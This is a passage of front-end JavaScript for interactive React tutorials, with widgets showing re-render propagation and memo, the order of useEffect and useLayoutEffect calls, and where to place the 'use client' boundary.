  const draw=hot=>{const li=n=>`<li><span class="node${hot&&hot.has(n.id)?' flash':''}" style="${hot&&hot.has(n.id)?'border-color:var(--c4)':''}">${n.memo?'memo(':''}${n.id}${n.memo?')':''} <span style="color:var(--mute);font-size:12px">· ${cnt[n.id]||0}</span></span>${n.kids.length?'<ul>'+n.kids.map(li).join('')+'</ul>':''}</li>`;tree.innerHTML=li(T);};
  const run=id=>{const hot=new Set();const walk=(n,root)=>{if(!root&&n.memo&&!(n.id==='List'&&inline))return;hot.add(n.id);cnt[n.id]=(cnt[n.id]||0)+1;n.kids.forEach(k=>walk(k,false));};walk(find(T,id),true);draw(hot);
    const skipped=['List','Sidebar'].filter(x=>find(T,x).memo&&!hot.has(x));
    note.textContent=`${hot.size} component${hot.size>1?'s':''} re-rendered.`+(id==='App'&&!skipped.length?' Every descendant re-renders by default, whether or not its props changed.':'')+(skipped.length?` ${skipped.join(' and ')} skipped thanks to memo, and so did ${skipped.length>1?'their':'its'} subtree.`:'')+(inline&&find(T,'List').memo&&hot.has('List')&&id!=='List'?' memo(List) was defeated: the inline style object is a new reference on every render.':'')+(id==='Item 2'?' State updates only re-render the owner and below; parents and siblings are untouched.':'');};
  c.onclick=e=>{const x=e.target.closest('button');if(!x)return;if(x.dataset.u)run(x.dataset.u);else{for(const k in cnt)delete cnt[k];draw();note.textContent='Counts reset.';}};
  t.onchange=e=>{if(e.target.dataset.m)find(T,e.target.dataset.m).memo=e.target.checked;else inline=e.target.checked;draw();};
  draw();note.textContent='Click a setState button.';
};

VIZ.effects=el=>{
  const b=hd(el,'Effect timing: the exact order','Parent renders Child. Both use useLayoutEffect and useEffect with cleanups. Pick a lifecycle event.');
  let strict=false;
  const c=document.createElement('div');c.className='ctrls';c.innerHTML='<label class="toggle"><input type="checkbox"> Strict Mode (development)</label>';b.appendChild(c);
  c.querySelector('input').onchange=e=>{strict=e.target.checked;show(cur)};
  const tag={render:['c1','render'],dom:['c4','commit'],paint:['c2','paint'],layout:['c3','layout'],effect:['c2','effect'],clean:['c4','cleanup']};
  const L={mount:[['render','Parent renders'],['render','Child renders'],['dom','DOM nodes inserted, refs attached'],['layout','Child useLayoutEffect'],['layout','Parent useLayoutEffect'],['paint','Browser paints'],['effect','Child useEffect'],['effect','Parent useEffect']],
    update:[['render','Parent renders (deps changed)'],['render','Child renders'],['dom','DOM mutations applied'],['clean','Child layout cleanup'],['clean','Parent layout cleanup'],['layout','Child useLayoutEffect'],['layout','Parent useLayoutEffect'],['paint','Browser paints'],['clean','Child effect cleanup'],['clean','Parent effect cleanup'],['effect','Child useEffect'],['effect','Parent useEffect']],
    unmount:[['clean','Parent layout cleanup'],['clean','Child layout cleanup'],['dom','DOM nodes removed'],['clean','Parent effect cleanup'],['clean','Child effect cleanup']]};
  const list=document.createElement('div');list.className='seq';const note=document.createElement('div');note.className='step-note';let cur='mount';
  const show=k=>{cur=k;let rows=L[k].slice();if(strict&&k==='mount')rows=rows.concat([['clean','Strict Mode: simulated unmount, all cleanups run'],['layout','Layout effects run again'],['effect','Effects run again']]);
    list.innerHTML=rows.map((r,i)=>`<div style="animation-delay:${i*40}ms"><b style="color:var(--${tag[r[0]][0]})">${tag[r[0]][1]}</b><span>${esc(r[1])}</span></div>`).join('');
    note.textContent=k==='mount'?(strict?'Strict Mode mounts, unmounts and remounts to prove your cleanups work. If a subscription doubles, a cleanup is missing.':'Children’s effects run before their parent’s: effects fire bottom-up, after the whole tree has committed.'):k==='update'?'Before re-running an effect, React runs the cleanup from the previous render, which saw the previous props and state.':'On unmount only cleanups run. Clear timers, abort fetches and remove listeners here.';};
  segs(b,'Event',[['mount','Mount'],['update','Update'],['unmount','Unmount']],'mount',show);
  b.appendChild(list);b.appendChild(note);show('mount');
};

VIZ.rsc=el=>{
  const b=hd(el,'Where you draw the ’use client’ boundary matters','A product page. Compare putting the directive at the page level vs only on the interactive leaves.');
  const T={page:[['layout.tsx','server'],['page.tsx','client'],['ProductInfo','client'],['Reviews','client'],['AddToCart','client'],['SearchBox','client']],leaf:[['layout.tsx','server'],['page.tsx','server'],['ProductInfo','server'],['Reviews','server'],['AddToCart','client'],['SearchBox','client']]};
  const JS={page:[100,'All six components plus their dependencies (date formatting, markdown renderer) ship and hydrate.'],leaf:[22,'Only the two interactive leaves ship JS. The rest arrives as rendered output in the RSC payload. Data is fetched on the server next to the components that need it.']};
  const out=document.createElement('div');
  const draw=k=>{out.innerHTML=`<div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(150px,1fr));gap:8px;margin-bottom:12px">${T[k].map(x=>`<div class="chip${x[1]==='client'?' acc':''}"><b class="mono" style="font-size:13px">${x[0]}</b><small>${x[1]==='client'?'Client Component':'Server Component'}</small></div>`).join('')}</div><div class="lane"><span>Client JS</span><div class="track"><div class="seg" style="left:0;width:${JS[k][0]}%;background:var(--c3)"></div></div><span class="mono" style="width:44px;text-align:right">${JS[k][0]}%</span></div><div class="step-note">${esc(JS[k][1])} Relative sizes are illustrative.</div>`;};
  segs(b,'"use client" at',[['page','page.tsx'],['leaf','interactive leaves only']],'page',draw);
  b.appendChild(out);draw('page');
  const lg=document.createElement('div');lg.className='legend';lg.style.color='var(--mute)';lg.innerHTML='<span><i style="border-color:var(--line)"></i>Server: runs only on the server, zero JS</span><span><i style="border-color:var(--acc)"></i>Client: SSR + hydrated in the browser</span>';b.appendChild(lg);
};
